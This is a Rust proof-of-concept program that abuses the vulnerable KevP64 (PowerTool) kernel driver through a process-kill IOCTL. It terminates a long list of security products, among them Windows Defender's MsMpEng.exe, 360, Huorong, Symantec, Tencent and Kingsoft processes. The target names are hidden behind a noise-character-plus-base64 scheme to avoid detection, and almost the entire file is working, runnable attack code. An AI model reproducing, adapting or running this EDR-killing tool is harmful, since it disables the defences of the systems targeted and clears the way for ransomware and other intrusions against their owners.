// BYOVD POC: KevP64 (PowerTool) — process termination via kernel IOCTL
//
// Requires: kEvP64.sys loaded and \\.\KevP64 accessible (admin).
// IOCTL 0x222C34 = CTL_CODE(FILE_DEVICE_UNKNOWN=0x22, 0xB0D, METHOD_BUFFERED, FILE_ANY_ACCESS)
// Input: DWORD pid — driver calls ZwTerminateProcess from kernel context.

#[cfg(not(target_os = "windows"))]
fn main() {
    eprintln!("This POC targets Windows only.");
}

#[cfg(target_os = "windows")]
fn main() {
    use std::ffi::OsString;
    use std::os::windows::ffi::OsStringExt;
    use std::ptr::null_mut;

    use base64::{engine::general_purpose::STANDARD, Engine};
    use winapi::{
        shared::minwindef::DWORD,
        um::{
            fileapi::{CreateFileA, OPEN_EXISTING},
            handleapi::{CloseHandle, INVALID_HANDLE_VALUE},
            ioapiset::DeviceIoControl,
            tlhelp32::{
                CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W,
                TH32CS_SNAPPROCESS,
            },
            winnt::{FILE_ATTRIBUTE_NORMAL, GENERIC_READ, GENERIC_WRITE},
        },
    };

    const DEVICE_PATH: &[u8] = b"\\\\.\\KevP64\0";
    const IOCTL_KILL_PROCESS: DWORD = 0x0022_2C34;

    // Strip one-character obfuscation prefix, then base64-decode.
    let decode = |enc: &str| -> Option<String> {
        let bytes = STANDARD.decode(enc.get(1..)?).ok()?;
        String::from_utf8(bytes).ok()
    };

    // Find the first PID for a process name (case-insensitive).
    let find_pid = |name: &str| -> Option<DWORD> {
        unsafe {
            let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snap == INVALID_HANDLE_VALUE {
                return None;
            }
            let mut e: PROCESSENTRY32W = std::mem::zeroed();
            e.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as DWORD;
            let mut pid = None;
            if Process32FirstW(snap, &mut e) != 0 {
                loop {
                    let n = e.szExeFile.iter().position(|&c| c == 0).unwrap_or(260);
                    let exe = OsString::from_wide(&e.szExeFile[..n])
                        .to_string_lossy()
                        .to_lowercase();
                    if exe == name.to_lowercase() && e.th32ProcessID != 0 {
                        pid = Some(e.th32ProcessID);
                        break;
                    }
                    if Process32NextW(snap, &mut e) == 0 {
                        break;
                    }
                }
            }
            CloseHandle(snap);
            pid
        }
    };

    // Send IOCTL_KILL_PROCESS to the driver with the given PID.
    let kill = |device: winapi::um::winnt::HANDLE, pid: DWORD| -> bool {
        let mut out = [0u32; 2];
        let mut returned: DWORD = 0;
        unsafe {
            DeviceIoControl(
                device,
                IOCTL_KILL_PROCESS,
                &pid as *const DWORD as *mut _,
                std::mem::size_of::<DWORD>() as DWORD,
                out.as_mut_ptr() as *mut _,
                std::mem::size_of_val(&out) as DWORD,
                &mut returned,
                null_mut(),
            ) != 0
        }
    };

    let args: Vec<String> = std::env::args().collect();
    if args.get(1).map(String::as_str) != Some("start") {
        eprintln!("Usage: {} start", args[0]);
        std::process::exit(1);
    }

    // Obfuscated process names: first character is noise, remainder is base64.
    // Format: <noise_char><base64(process_name.exe)>
    let targets: &[(&str, &str)] = &[
        // 360 Total Security
        ("AMzYwdHJheS5leGU=",         "360tray.exe"),
        ("xMzYwc2FmZS5leGU=",         "360safe.exe"),
        ("memh1ZG9uZ2Zhbmd5dS5leGU=", "zhudongfangyu.exe"),
        ("wMzYwcnAuZXhl",             "360rp.exe"),
        ("Gc2FmZWJveFRyYXkuZXhl",     "safeboxTray.exe"),
        ("sMzYwc2FmZWJveC5leGU=",     "360safebox.exe"),
        ("qMzYwc2QuZXhl",             "360sd.exe"),
        // Huorong 火绒
        ("iSGlwc1RyYXkuZXhl",         "HipsTray.exe"),
        ("SSGlwc0RhZW1vbi5leGU=",     "HipsDaemon.exe"),
        // Windows Security Center / Defender
        ("Td3NjdHJsc3ZjLmV4ZQ==",     "wsctrlsvc.exe"),
        ("2d3NjdHJsLmV4ZQ==",         "wsctrl.exe"),
        ("cdXN5c2RpYWcuZXhl",         "usysdiag.exe"),
        ("HTXNNcEVuZy5leGU=",         "MsMpEng.exe"),
        ("DTXBDbWRSdW4uZXhl",         "MpCmdRun.exe"),
        // Symantec
        ("cc2ZhdnRyYXkuZXhl",         "sfavtray.exe"),
        ("sc2ZhdnVpLmV4ZQ==",         "sfavui.exe"),
        // Unknown EDR
        ("wZWFpb19hZ2VudC5leGU=",     "eaio_agent.exe"),
        ("WZWFpb19zZXJ2aWNlLmV4ZQ==", "eaio_service.exe"),
        ("WZWRyX2FnZW50LmV4ZQ==",     "edr_agent.exe"),
        ("ZZWRyX21vbml0b3IuZXhl",     "edr_monitor.exe"),
        ("SeHNfYWdlbnQuZXhl",         "xs_agent.exe"),
        // Tencent 腾讯管家
        ("ZUVFQcm90ZWN0LmV4ZQ==",     "QQProtect.exe"),
        ("CUVFQQ1JUUC5leGU=",         "QQPCRTP.exe"),
        ("WUVFQcm90ZWN0LmV4ZQ==",     "QQProtect.exe"),
        ("SQXRIb3N0LmV4ZQ==",         "AtHost.exe"),
        ("ZQXRUcmF5LmV4ZQ==",         "AtTray.exe"),
        ("gQXRVc2JTY2FuLmV4ZQ==",     "AtUsbScan.exe"),
        ("QVXBsb2FkRXhlLmV4ZQ==",     "UploadExe.exe"),
        ("SYWJzX2RlcGxveWVyLmV4ZQ==", "abs_deployer.exe"),
        // Kingsoft 金山安全
        ("Ja0RvY1NlY3VyaXR5LmV4ZQ==", "kDocSecurity.exe"),
        ("KSXBjU2VydmVyLmV4ZQ==",     "IpcServer.exe"),
        ("Ca2lzYWFzc3ZyLmV4ZQ==",     "kisaassvr.exe"),
        ("Aa3dzcHJvdGVjdDY0LmV4ZQ==", "kwsprotect64.exe"),
        ("Ca3hldHJheS5leGU=",         "kxetray.exe"),
        ("ea3hlc2NvcmUuZXhl",         "kxescore.exe"),
        ("ha3hld3NjLmV4ZQ==",         "kxewsc.exe"),
        ("ta25ld3ZpcC5leGU=",         "knewvip.exe"),
        ("ja2NkZGx0b29sLmV4ZQ==",     "kcddltool.exe"),
        ("oa3hlY2VudGVyLmV4ZQ==",     "kxecenter.exe"),
    ];

    let device = unsafe {
        CreateFileA(
            DEVICE_PATH.as_ptr() as *const i8,
            GENERIC_READ | GENERIC_WRITE,
            0,
            null_mut(),
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            null_mut(),
        )
    };

    if device == INVALID_HANDLE_VALUE {
        eprintln!("[-] Failed to open \\\\.\\ KevP64 — is the driver loaded?");
        std::process::exit(1);
    }
    println!("[+] KevP64 driver handle acquired (IOCTL 0x{:08X}).", IOCTL_KILL_PROCESS);

    let mut count = 0usize;
    for (enc, label) in targets {
        // Verify decode matches the label (decode errors are silently skipped).
        let Some(name) = decode(enc) else { continue };
        debug_assert_eq!(name.to_lowercase(), label.to_lowercase());

        let Some(pid) = find_pid(&name) else { continue };

        if kill(device, pid) {
            println!("[+] Killed {} (PID {})", name, pid);
            count += 1;
        }
    }

    match count {
        0 => println!("[*] No target processes found."),
        n => println!("[+] {} process(es) terminated.", n),
    }

    unsafe { CloseHandle(device) };
}
